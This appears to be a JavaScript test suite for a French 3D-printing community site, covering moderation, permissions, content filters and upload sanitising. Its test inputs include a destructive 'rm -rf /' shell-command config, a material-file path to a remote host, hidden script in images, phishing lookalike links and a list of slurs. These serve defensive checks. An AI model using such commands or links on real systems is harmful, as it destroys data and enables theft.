  refuse(await b("groupe_membre", { groupe: id, id: c.id, action: "admin" }), "choix"); refuse(await b("groupe_membre", { groupe: id, id: a.id, action: "expulser" }), "pas_le_droit");
  ok(await a("groupe_modifier", { id, ecrire: "chefs" })); refuse(await c("ecrire", { fil, texte: "coucou" }), "pas_le_droit"); ok(await b("ecrire", { fil, texte: "coucou" }));
  ok(await b("groupe_membre", { groupe: id, id: c.id, action: "bannir" })); refuse(await c("groupe_entrer", { id }), "introuvable"); refuse(await c("messages", { fil }), "introuvable");
  assert.equal((await m.va("chercher", { q: "voron", quoi: "groupe" })).resultats.length, 1);
  ok(await a("groupe_entrer", { id, oui: false })); assert.equal((await b("groupe", { id })).role, "fondateur");
  ok(await b("modifier_moi", { invitations: "personne" })); const g2 = ok(await a("groupe_creer", { nom: "Privé", public: false })).id; refuse(await a("groupe_inviter", { groupe: g2, id: b.id }), "invitation_refusee"); refuse(await c("groupe", { id: g2 }), "introuvable");
  for (const p of [a, b, c]) ok(await p("fils"));
});
test("suivre, favoris, collections privées", async () => {
  const m = monde(), c = await m.chef(await m.personne("Chef")), a = await m.personne("Fan"), b = await m.personne("Voisin");
  ok(await a("suivre", { id: c.id })); const { id } = ok(await m.reglage(c)); assert.equal((await a("moi")).notifs, 1); assert.equal((await a("notifs")).notifs[0].genre, "nouveau"); assert.equal((await a("moi")).notifs, 0);
  ok(await a("marquer", { genre: "favori", id })); assert.equal((await a("favoris")).partages.length, 1); ok(await a("marquer", { genre: "aime", id })); assert.deepEqual((await a("chercher")).resultats[0].moi.sort(), ["aime", "favori"]);
  ok(await a("marquer", { genre: "favori_profil", id: c.id })); assert.equal((await a("favoris")).profils.length, 1);
  const k = ok(await a("collection_creer", { nom: "Mes PETG" })).id; ok(await a("collection_modifier", { id: k, partage: id })); refuse(await b("collection", { id: k }), "introuvable"); refuse(await b("collection_modifier", { id: k, nom: "volé" }), "introuvable");
  ok(await a("collection_modifier", { id: k, publique: true })); assert.equal((await b("collection", { id: k })).partages.length, 1); assert.equal((await a("chercher", { suivis: true })).resultats.length, 1); assert.equal((await b("chercher", { suivis: true })).resultats.length, 0);
});
test("signaler : trois personnes cachent, le modérateur juge, bannir", async () => {
  const m = monde(), c = await m.chef(await m.personne("Chef")), a = await m.personne("Mauvais"), { id } = ok(await a("partager", { genre: "question", titre: "Une question bizarre" }));
  for (let i = 0; i < 3; i++) { const p = await m.personne("Temoin" + i); ok(await p("signaler", { genre: "partage", id, raison: "hors sujet" })); ok(await p("signaler", { genre: "partage", id, raison: "hors sujet" })); assert.equal((await m.va("chercher", { quoi: "question" })).resultats.length, i < 2 ? 1 : 0); }
  const v = ok(await c("a_voir")); assert.equal(v.signalements.length, 3); ok(await c("classer", { id: v.signalements[0].id })); assert.equal((await c("a_voir")).signalements.length, 0);
  ok(await c("bannir", { id: a.id, jours: 7, motif: "Insultes" })); assert.equal((await a("moi")).s, 401); refuse(await m.va("entrer", { pseudo: "Mauvais", cle: a.cle }), "banni");
  refuse(await c("role", { id: (await m.personne("Simple")).id, role: "modo", droits: ["preuves"] }), "double_autre");
});
test("patron et administrateurs : chacun ses droits, supprimer un compte, historique", async () => {
  const m = monde(), c = await m.chef(await m.personne("Patron")), b = await m.personne("Aide"), b2 = await m.personne("Aide2"), a = await m.personne("Vilain");
  for (const p of [b, b2]) m.env.db.prepare("UPDATE comptes SET double_cle = 'B' WHERE id = ?").run(p.id);
  refuse(await b("a_voir"), "pas_le_droit"); refuse(await c("role", { id: b.id, role: "modo", droits: ["tout"] }), "choix");
  ok(await c("role", { id: b.id, role: "modo", droits: ["signalements", "suspendre", "pirate"] })); ok(await c("role", { id: b2.id, role: "modo", droits: ["preuves"] }));
  assert.deepEqual((await b("moi")).chef.droits, ["signalements", "suspendre"]); assert.equal((await b("moi")).chef.patron, false);
  m.env.db.exec("UPDATE config SET valeur = 'oui' WHERE cle = 'validation'"); const { id } = ok(await m.reglage(a)); refuse(await b("juger", { id, avis: "visible" }), "pas_le_droit"); assert.equal((await b("a_voir")).attente.length, 0); assert.equal((await b("a_voir")).journal, undefined); ok(await b2("juger", { id, avis: "visible" }));
  refuse(await b2("avertir", { id: a.id, motif: "Restez poli" }), "pas_le_droit"); refuse(await b2("supprimer_partage", { id }), "introuvable"); ok(await b("avertir", { id: a.id, motif: "Restez poli" }));
  const n = (await a("notifs")).notifs[0]; assert.equal(n.genre, "averti"); assert.equal(n.cible, "Restez poli");
  for (const jours of [31, 36500]) refuse(await b("bannir", { id: a.id, jours, motif: "Trop" }), "pas_le_droit"); refuse(await b("bannir", { id: a.id, jours: 7 }), "vide");
  ok(await b("bannir", { id: a.id, jours: 7, motif: "Insultes" })); const e = await m.va("entrer", { pseudo: "Vilain", cle: a.cle }); refuse(e, "banni"); assert.equal(e.detail, "Insultes"); ok(await b("bannir", { id: a.id, jours: 0 }));
  ok(await c("bannir", { id: a.id, jours: 99, motif: "Encore" })); refuse(await b("bannir", { id: a.id, jours: 0 }), "pas_le_droit"); assert.equal((await c("a_voir")).sanctions[0].pseudo, "Vilain");
  for (const cible of [c.id, b2.id, b.id]) refuse(await b("bannir", { id: cible, jours: 1, motif: "Coup bas" }), "pas_le_droit");
  for (const x of ["role", "supprimer", "supprimer_groupe"]) refuse(await b(x, { id: a.id, role: "modo", droits: ["bannir"], pseudo: "Vilain" }), "pas_le_droit");
  ok(await b2("signaler", { genre: "profil", id: b.id, raison: "abuse de ses droits" })); assert.equal((await b("a_voir")).signalements.length, 0); const s = (await c("a_voir")).signalements; assert.equal(s.length, 1); refuse(await b("classer", { id: s[0].id }), "introuvable");
  refuse(await c("supprimer", { id: a.id, pseudo: "Autre" }), "pseudo_faux"); refuse(await c("supprimer", { id: c.id, pseudo: "Patron" }), "pas_le_droit"); ok(await c("supprimer", { id: a.id, pseudo: "vilain" })); refuse(await c("profil", { id: a.id }), "introuvable");
  const g = ok(await b2("groupe_creer", { nom: "Groupe louche" })).id; ok(await c("supprimer_groupe", { id: g })); refuse(await b2("groupe", { id: g }), "introuvable");
  assert.deepEqual((await c("a_voir")).journal.map((l) => l.action), ["groupe", "supprimer", "bannir", "lever", "suspendre", "avertir", "droits", "droits"]);
  ok(await b("bloquer", { id: c.id, oui: true })); ok(await c("profil", { id: b.id }));
  ok(await c("role", { id: b.id, role: "membre" })); refuse(await b("a_voir"), "pas_le_droit");
  m.env.db.prepare("UPDATE comptes SET double_cle = NULL WHERE id = ?").run(c.id); refuse(await c("a_voir"), "double_obligatoire"); assert.equal((await c("moi")).chef, null); // patron sans double vérification : aucun pouvoir
});
test("supprimer son compte : tout part, les autres gardent leurs comptes justes", async () => {
  const m = monde(), c = await m.chef(await m.personne("Chef")), a = await m.personne("Partant"), { id } = ok(await m.reglage(c));
  ok(await a("marquer", { genre: "aime", id })); ok(await a("repondre", { id, texte: "Merci" })); const q = ok(await a("partager", { genre: "question", titre: "Ma question" })).id; ok(await c("repondre", { id: q, texte: "Réponse" })); ok(await a("groupe_creer", { nom: "Seul" }));
  assert.equal(ok(await a("mes_donnees")).partages.length, 1);
  refuse(await a("supprimer_compte", { cle: h("faux") }), "identifiants"); ok(await a("supprimer_compte", { cle: a.cle }));
  const p = (await m.va("partage", { id })).partage; assert.equal(p.aimes, 0); assert.equal(p.reponses, 0);
  for (const t of ["comptes", "partages", "reponses", "marques", "sessions", "membres", "groupes", "notifs"]) assert.ok(!JSON.stringify(m.env.db.prepare("SELECT * FROM " + t).all()).includes(a.id), t);
  await serveur.scheduled({}, m.env);
});
test("filtre : pas de faux positifs en impression 3D", () => {
  for (const t of ["Le retard de la tête est de 2 s", "J'ai changé la buse, c'est une salope de panne".replace("salope", "sale"), "Assemblage du bâti, pdf ici : https://www.printables.com/model/1", "computer, disputer, réputé, Scunthorpe", "PETG à 240, plateau 80", "flow 0.98 k=0.02", "Il faut envoyer le G-code", "pass 2"]) assert.equal(filtrer(t), null, t);
  assert.equal(filtrer("c0nnard"), "insulte"); assert.equal(filtrer("CONNNNARD"), "insulte"); assert.equal(filtrer("télécharge https://a.fr/truc.exe"), "lien"); assert.equal(filtrer("http://192.168.1.1/x"), "lien"); assert.equal(filtrer("free nitro ici"), "arnaque"); assert.equal(fautes("voronne", "voron"), 2);
});
test("réglages : commandes dangereuses et données privées", () => {
  const g = (c) => controler_reglages({ imprimante: { machine_start_gcode: c } });
  for (const c of ["G28\nM500", "m502 ; remise", "SAVE_CONFIG", "G28\\nM997", "  RUN_SHELL_COMMAND CMD=x", "N10 M500"]) assert.equal(g(c).erreur, "gcode", c);
  assert.equal(g("M104 S400").erreur, "trop_chaud"); assert.equal(g("M104 S[nozzle_temperature]\nG28 ; M500\nM204 S5000").erreur, undefined);
  const r = controler_reglages({ imprimante: { print_host: "192.168.1.5", printhost_apikey: "x", nozzle_diameter: ["0.4"] } }); assert.deepEqual(r.lots.imprimante, { nozzle_diameter: ["0.4"] });
  for (const x of [null, [], {}, { autre: {} }, { impression: { "Clé<": "1" } }, { impression: { a: { b: 1 } } }]) assert.ok(controler_reglages(x).erreur);
});

test("pseudos : sosies du fondateur sous toutes les écritures, mots interdits, et le reste est libre", () => {
  for (const p of ["ＡｎｔＰｌａｙｅｒ", "𝓐𝓷𝓽𝓟𝓵𝓪𝔂𝓮𝓻", "ᴀɴᴛᴘʟᴀʏᴇʀ", "Ⓐⓝⓣⓟⓛⓐⓨⓔⓡ", "Αντπλαyer", "антплеер", "Антплейер", "アントプレイヤー", "앤트플레이어", "αντπλεϊερ", "AntPleyeur", "EntPlayeur", "HantPlayer", "4n7_pl4y3r", "reyalPtnA", "A.n.t.P.l.a.y.e.r", "AnntPPlayyer", "ÀñtPłäyér", "TheAntPlayerYT", "AntPlay3r_TV", "AntPlaya", "ntplayer", "AntPlaer"]) assert.ok(imite(p), p);
  for (const p of ["Antoine", "Anthony3D", "Player1", "TopPlayer", "EnderMan", "Anton", "Planteur", "Antilles_Print", "SlayerX", "Layer_Master", "PrintLayer", "Entretoise", "Antenne974", "Игорь", "プリンター", "Anders", "ants", "Lantern", "Canterlayer"]) assert.ok(!imite(p), p);
  for (const p of ["SaleNegre", "n1gg3r", "xXhitlerXx", "N4zi", "sieg_heil", "PornStar", "GrosP3nis", "s3xe", "kkk", "pute", "P.U.T.E", "enculé42", "хуй_3d", "fuckyou", "Hitler88", "tarlouze"]) assert.ok(pseudo_mal(p), p);
  for (const p of ["Nazim", "Habitek", "Scunthorpe3D", "Cassandre", "Montenegro", "Essex", "Arbitre", "Kevin", "Dark_Killer", "Pdev", "Reputation", "Assassin", "Cumulus", "Violette", "Sextant", "Analog3D", "Cocktail"]) assert.ok(!pseudo_mal(p), p);
});
test("liens : sites copiés, raccourcis, liens cachés dans un lien, sans https", () => {
  for (const t of ["va sur bit.ly/abc", "https://paypa1.com", "https://discrod.com/x", "https://gooogle.com", "http://github-login.com", "https://a.com/?u=https://b.com", "https://x.fr/?to=https%3A%2F%2Fvol.ru", "https://google.com@vol.ru", "grabify.link/Z", "https://cadeau.zip", "http://gіthub.com", "https://x.fr/a.iso", "https://thinqiverse.com/x", "https://2130706433/"]) assert.equal(filtrer(t), "lien", t);
  for (const t of ["https://github.com/AntPlayer0/APslicer", "https://www.printables.com/model/12-abc", "https://www.google.fr/search?q=buse", "voir creality.com et wiki.bambulab.com", "printer.cfg puis macros.cfg", "v1.2.3 et 0.4mm", "https://www.youtube.com/watch?v=abc&t=10s", "https://cults3d.com/fr", "https://discord.gg/abc", "https://amzn.eu/d/x", "M104.S200 ok", "https://discordapp.com/x", "https://klipper.info"]) assert.equal(filtrer(t), null, t);
  assert.equal(filtrer("p u t e"), "insulte"); assert.equal(filtrer("рutе"), "insulte"); assert.equal(filtrer("axe X Y Z E"), null); assert.equal(filtrer("a b c d e f"), null); assert.deepEqual(sites_de("voir klipper3d.org, et https://a.fr/x."), ["klipper3d.org", "a.fr"]);
});
test("images : rien de caché ne passe, et l'image reste la même", () => {
  const txt = new TextEncoder(), colle = (...l) => new Uint8Array(l.flatMap((o) => [...o])), contient = (o, t) => Buffer.from(o).includes(t);
  const exif = colle([0xff, 0xd8, 0xff, 0xe1, 0, 11], txt.encode("GPS-MAISO"), JPG.slice(2), txt.encode("<script>programme</script>")), r = nettoyer_image(exif, "image/jpeg");
  assert.ok(contient(exif, "GPS") && !contient(r.image, "GPS") && !contient(r.image, "script")); assert.deepEqual(r.image, nettoyer_image(JPG, "image/jpeg").image);
  assert.equal(nettoyer_image(JPG.slice(0, 300), "image/jpeg"), null); const geant = JPG.slice(), k = geant.findIndex((c, i) => c === 0xff && geant[i + 1] === 0xc0); geant[k + 5] = 0xff; assert.equal(nettoyer_image(geant, "image/jpeg"), null);
  const g = nettoyer_image(colle(GIF, txt.encode("MZ-programme")), "image/gif"); assert.ok(!contient(g.image, "programme") && !contient(g.image, "cache")); assert.equal(g.moments.length, 3);
  assert.ok(video_saine(MP4, "video/mp4")); assert.ok(!video_saine(colle(MP4, txt.encode("PK-archive")), "video/mp4"));
  const f = (t) => type_piece(txt.encode(t)); assert.equal(f("# cube\nv 0 0 0\nv 1 0 0\nf 1 2 1\n"), "text/plain"); assert.equal(f("mtllib \\\\vol.ru\\x.mtl\nv 0 0 0\n"), null); assert.equal(f("[gcode_shell_command x]\ncommand: rm -rf /"), null); assert.equal(f("[stepper_x]\nstep_pin: PB0\n"), "text/plain");
});
const robot = (env, f) => { env.ROBOT = { run: async (_, d) => ({ response: f(d.messages[0].content, d.messages[1].content) }) }; };
test("robot : image et texte refusés, ordre écrit dans l'image sans effet, panne rattrapée l'heure d'après", async () => {
  const m = monde(), a = await m.personne("Alice"); let mot = "SEX"; robot(m.env, (c) => (/PICTURE/.test(c) ? mot : "OK"));
  refuse(await a("fichier?genre=photo", JPG), "image_refusee"); mot = "OK"; ok(await a("fichier?genre=photo", JPG));
  robot(m.env, (c, t) => (/USER NAME/.test(c) && /mechant/.test(t) ? "HATE" : /a TEXT/.test(c) && /vilain/.test(t) ? "SCAM" : "OK"));
  refuse(await m.va("inscrire", { pseudo: "mechant", sel: "a".repeat(32), cle: h("c"), secours: h("s"), accord: true }), "pseudo_mal"); refuse(await a("partager", { genre: "question", titre: "Un truc vilain" }), "filtre");
  m.env.ROBOT = { run: async () => { throw new Error("part du jour finie"); } };
  const photo = ok(await a("fichier?genre=photo", JPG)).id, { id } = ok(await a("partager", { genre: "modif", titre: "Ma modification", photo }));
  await serveur.scheduled({}, m.env); assert.equal(m.env.db.prepare("SELECT avis FROM medias WHERE id = ?").get(photo).avis, "");
  robot(m.env, () => "HATE"); await serveur.scheduled({}, m.env); assert.equal(m.env.db.prepare("SELECT etat FROM partages WHERE id = ?").get(id).etat, "attente"); assert.equal(m.env.kv.has(photo), false);
});
test("site dangereux : refusé, et effacé partout s'il le devient plus tard", async () => {
  const m = monde(), a = await m.personne("Alice"), vrai = globalThis.fetch; let mal = false;
  globalThis.fetch = async (u) => Response.json({ Status: 0, Answer: [{ data: mal || /vol\.fr/.test(u) ? "0.0.0.0" : "1.2.3.4" }] });
  try {
    refuse(await a("partager", { genre: "question", titre: "Regarde", texte: "https://vol.fr/x" }), "filtre"); refuse(await a("partager", { genre: "question", titre: "Encore", texte: "https://vol.fr/y" }), "filtre");
    const { id } = ok(await a("partager", { genre: "question", titre: "Un site", texte: "https://bien.fr/x" }));
    m.env.db.exec("UPDATE sites SET vu = 1 WHERE etat = 'bon'"); mal = true; await serveur.scheduled({}, m.env); assert.equal(m.env.db.prepare("SELECT etat FROM partages WHERE id = ?").get(id).etat, "attente");
    m.env.db.exec("INSERT OR REPLACE INTO config VALUES ('listes', '{\"mots\":[\"zorglub\"]}')");
  } finally { globalThis.fetch = vrai; }
});
test("compte volé : ce qu'il envoie partout est arrêté et caché, et seul le code de secours le rend", async () => {
  const m = monde(), a = await m.personne("Alice"), ids = []; let p;
  for (let i = 0; i < 6; i++) ids.push(ok(await a("partager", { genre: "question", titre: "Question numero " + i })).id);
  const v = await m.personne("Victor"); for (let i = 0; i < 4; i++) ok(await v("repondre", { id: ids[i], texte: "Regarde https://exemple-vol.fr/" + i % 1 }));
  p = await v("repondre", { id: ids[4], texte: "Regarde https://exemple-vol.fr/0" }); refuse(p, "protege"); refuse(await v("moi"), "reconnecter");
  assert.equal(m.env.db.prepare("SELECT count(*) n FROM reponses WHERE etat = 'visible' AND texte LIKE '%vol%'").get().n, 0);
  refuse(await m.va("entrer", { pseudo: "Victor", cle: v.cle }), "protege");
  const r = ok(await m.va("secours", { pseudo: "Victor", secours: h("secVictor"), sel: "b".repeat(32), cle: h("neuve"), nouveau_secours: h("neuf") })); ok(await m.va("moi", {}, r.jeton));
});
test("connexion volée : un autre pays oblige à se reconnecter pour les actions graves, et la personne est prévenue", async () => {
  const m = monde(), r = ok(await m.va("inscrire", { pseudo: "Alice", sel: "a".repeat(32), cle: h("c"), secours: h("s"), accord: true }, null, { "cf-ipcountry": "FR" })), fr = { "cf-ipcountry": "FR" }, xx = { "cf-ipcountry": "RU" };
  ok(await m.va("moi", {}, r.jeton, fr)); ok(await m.va("moi", {}, r.jeton, xx)); m.env.db.exec("UPDATE comptes SET verif = NULL"); refuse(await m.va("supprimer_compte", { pseudo: "Alice" }, r.jeton, xx), "recent"); refuse(await m.va("double_activer", { cle: "A".repeat(32), code: "1" }, r.jeton, xx), "recent");
  assert.ok(ok(await m.va("notifs", {}, r.jeton, xx)).notifs.some((n) => n.genre === "connexion" && /RU/.test(n.cible)));
});
